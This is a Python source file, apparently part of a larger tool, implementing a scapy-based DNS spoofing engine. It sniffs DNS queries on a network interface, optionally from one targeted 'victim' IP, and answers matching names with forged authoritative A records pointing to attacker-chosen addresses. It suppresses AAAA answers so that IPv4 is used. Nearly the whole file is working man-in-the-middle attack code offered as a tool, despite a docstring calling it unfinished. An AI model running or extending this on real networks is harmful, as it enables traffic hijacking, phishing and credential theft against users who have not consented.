"""The DNS spoofing engine.
Still working on it, not functional yet
"""

from __future__ import annotations

import logging
from typing import Optional

from scapy.all import (
    DNS,
    DNSRR,
    IP,
    UDP,
    get_if_addr,
    send,
    sniff,
)
from scapy.packet import Packet

from .rules import SpoofRules

log = logging.getLogger("dns_spoof")

_QTYPE_A = 1
_QTYPE_AAAA = 28


class DnsSpoofer:
    def __init__(
        self,
        rules: SpoofRules,
        iface: Optional[str] = None,
        victim_ip: Optional[str] = None,
        ttl: int = 300,
        answer_aaaa: bool = True,
        store_count: bool = True,
    ) -> None:
        self.rules = rules
        self.iface = iface
        self.victim_ip = victim_ip
        self.ttl = ttl
        self.answer_aaaa = answer_aaaa
        self.store_count = store_count
        self.spoofed = 0

    def _bpf_filter(self) -> str:
        base = "udp port 53 and (udp[10] & 0x80) = 0"
        if self.victim_ip:
            return f"src host {self.victim_ip} and {base}"
        return base

    def _handle(self, pkt: Packet) -> None:
        if not pkt.haslayer(DNS) or pkt[DNS].qr != 0 or pkt[DNS].qd is None:
            return

        question = pkt[DNS].qd
        qname = question.qname.decode(errors="replace") if isinstance(
            question.qname, bytes
        ) else str(question.qname)
        qtype = int(question.qtype)

        spoof_ip = self.rules.match(qname)
        if spoof_ip is None:
            return 

        if qtype == _QTYPE_A:
            answer = DNSRR(rrname=question.qname, type="A", ttl=self.ttl, rdata=spoof_ip)
            reply = self._build_reply(pkt, answer=answer)
        elif qtype == _QTYPE_AAAA and self.answer_aaaa:
            reply = self._build_reply(pkt, answer=None)
        else:
            return

        send(reply, iface=self.iface, verbose=False)
        if self.store_count:
            self.spoofed += 1
        log.info("spoofed %s (type %d) for %s -> %s",
                 qname.rstrip("."), qtype, pkt[IP].src, spoof_ip)

    def _build_reply(self, query: Packet, answer: Optional[DNSRR]) -> Packet:
        dns = DNS(
            id=query[DNS].id,
            qr=1,           
            aa=1,           
            qd=query[DNS].qd,
            ancount=1 if answer is not None else 0,
            an=answer,
        )
        return (
            IP(src=query[IP].dst, dst=query[IP].src)
            / UDP(sport=query[UDP].dport, dport=query[UDP].sport)
            / dns
        )

    def run(self, count: int = 0) -> None:
        redirect_note = ""
        if self.rules.match("*") is None:
            redirect_note = ""
        log.info("DNS spoofer starting on iface=%s victim=%s",
                 self.iface or "default", self.victim_ip or "any")
        log.info("rules:\n%s", self.rules.describe())
        try:
            sniff(
                iface=self.iface,
                filter=self._bpf_filter(),
                prn=self._handle,
                store=False,
                count=count,
            )
        except KeyboardInterrupt:
            pass
        finally:
            log.info("DNS spoofer stopped. %d queries spoofed.", self.spoofed)


def own_ip(iface: Optional[str] = None) -> str:
    from scapy.all import conf

    return get_if_addr(iface or conf.iface)
